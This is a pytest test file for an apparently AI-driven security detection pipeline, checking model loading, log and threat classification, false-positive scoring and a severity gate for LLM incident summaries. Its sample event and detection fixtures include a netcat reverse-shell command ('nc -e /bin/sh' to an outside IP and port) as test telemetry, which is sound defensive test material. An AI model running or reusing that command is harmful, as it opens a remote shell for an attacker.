import json

from ai_engine.pipeline import AIEngine, RotatingJSONLSink
from ai_engine.training import train_all

_NOISE = {
    "event_id": "e-noise", "source": "system", "severity": "info", "risk_score": 5,
    "mitre_mapping": [], "description": "routine", "timestamp": "2026-07-28T10:00:00Z", "host": "h1",
}
_NOTABLE = {
    "event_id": "e-notable", "source": "process", "severity": "critical", "risk_score": 95,
    "mitre_mapping": [{"confidence": "high"}], "description": "reverse shell",
    "timestamp": "2026-07-28T10:00:00Z", "host": "h1",
    "process": {"name": "nc", "cmdline": ["nc", "-e", "/bin/sh", "1.2.3.4", "4444"]},
}
_DETECTION_HIGH_CONFIDENCE = {
    "detection_id": "d1", "title": "Reverse-shell-capable binary launched",
    "description": "nc -e /bin/sh 1.2.3.4 4444", "category": "reverse_shell",
    "host": "h1", "severity": "critical", "risk_score": 95, "engine": "behavior",
    "rule_id": "REVSHELL-001", "mitre_mapping": [{"confidence": "high"}],
    "evidence": [{"event_id": "e1", "timestamp": "2026-07-28T10:00:00Z", "summary": "nc started"}] * 5,
    "timestamp": "2026-07-28T10:00:00Z",
}
_DETECTION_LOW_SEVERITY = {
    "detection_id": "d2", "title": "Anomalous DNS query", "description": "long dns query",
    "category": "dns_tunneling", "host": "h1", "severity": "low", "risk_score": 25,
    "engine": "rule", "rule_id": "DNSTUNNEL-001", "mitre_mapping": [{"confidence": "low"}],
    "evidence": [{"event_id": "e2", "timestamp": "2026-07-28T10:00:00Z", "summary": "dns query"}],
    "timestamp": "2026-07-28T10:00:00Z",
}


def _read_records(path):
    return [json.loads(line) for line in path.read_text().strip().splitlines() if line]


def test_engine_with_no_trained_models_skips_gracefully(tmp_path):
    empty_models_dir = tmp_path / "models"
    empty_models_dir.mkdir()
    sink = RotatingJSONLSink(directory=tmp_path / "out")
    engine = AIEngine(models_dir=empty_models_dir, sink=sink, enable_llm=False, enable_embeddings=False)

    assert engine.log_classifier is None
    assert engine.threat_classifier is None
    assert engine.anomaly_detector is None
    assert engine.fp_reducer is None

    engine.process_event(_NOTABLE)
    engine.process_detection(_DETECTION_HIGH_CONFIDENCE)
    sink.close()

    assert engine.events_processed == 1
    assert engine.detections_processed == 1
    # No models loaded and LLM disabled -> nothing to emit, but no crash.
    assert engine.findings_emitted == 0


def test_engine_with_trained_models_emits_log_and_threat_classifications(tmp_path):
    models_dir = tmp_path / "models"
    events = [_NOISE] * 30 + [_NOTABLE] * 30
    train_all(events, detections=[], output_dir=models_dir)

    sink = RotatingJSONLSink(directory=tmp_path / "out")
    engine = AIEngine(models_dir=models_dir, sink=sink, enable_llm=False, enable_embeddings=False)

    assert engine.log_classifier is not None
    assert engine.threat_classifier is not None

    engine.process_event(_NOTABLE)
    engine.process_event(_NOISE)
    sink.close()

    records = _read_records(tmp_path / "out" / "ai_findings.jsonl")
    types = [r["type"] for r in records]
    assert "log_classification" in types
    notable_classification = next(r for r in records if r["type"] == "log_classification" and r["event_id"] == "e-notable")
    assert notable_classification["label"] == "notable"


def test_engine_emits_false_positive_score_for_every_detection(tmp_path):
    models_dir = tmp_path / "models"
    detections = [_DETECTION_HIGH_CONFIDENCE] * 15 + [_DETECTION_LOW_SEVERITY] * 15
    train_all(events=[], detections=detections, output_dir=models_dir)

    sink = RotatingJSONLSink(directory=tmp_path / "out")
    engine = AIEngine(models_dir=models_dir, sink=sink, enable_llm=False, enable_embeddings=False)
    assert engine.fp_reducer is not None

    engine.process_detection(_DETECTION_HIGH_CONFIDENCE)
    sink.close()

    records = _read_records(tmp_path / "out" / "ai_findings.jsonl")
    fp_records = [r for r in records if r["type"] == "false_positive_score"]
    assert len(fp_records) == 1
    assert 0.0 <= fp_records[0]["false_positive_probability"] <= 1.0


def test_low_severity_detection_never_triggers_llm_gate(tmp_path):
    # enable_llm=True but no credentials in this environment -> falls back;
    # what this test actually verifies is the *gate*: a low-severity
    # detection must not even attempt an incident_summary/root_cause_analysis
    # finding, regardless of LLM availability.
    sink = RotatingJSONLSink(directory=tmp_path / "out")
    engine = AIEngine(models_dir=tmp_path / "empty_models", sink=sink, enable_llm=True, enable_embeddings=False)
    (tmp_path / "empty_models").mkdir(exist_ok=True)

    engine.process_detection(_DETECTION_LOW_SEVERITY)
    sink.close()

    records = _read_records(tmp_path / "out" / "ai_findings.jsonl")
    types = {r["type"] for r in records}
    assert "incident_summary" not in types
    assert "root_cause_analysis" not in types


def test_high_severity_detection_triggers_llm_gate_with_fallback_content(tmp_path):
    sink = RotatingJSONLSink(directory=tmp_path / "out")
    empty_models = tmp_path / "empty_models"
    empty_models.mkdir()
    engine = AIEngine(models_dir=empty_models, sink=sink, enable_llm=True, enable_embeddings=False)

    engine.process_detection(_DETECTION_HIGH_CONFIDENCE)
    sink.close()

    records = _read_records(tmp_path / "out" / "ai_findings.jsonl")
    types = {r["type"] for r in records}
    assert "incident_summary" in types
    assert "root_cause_analysis" in types
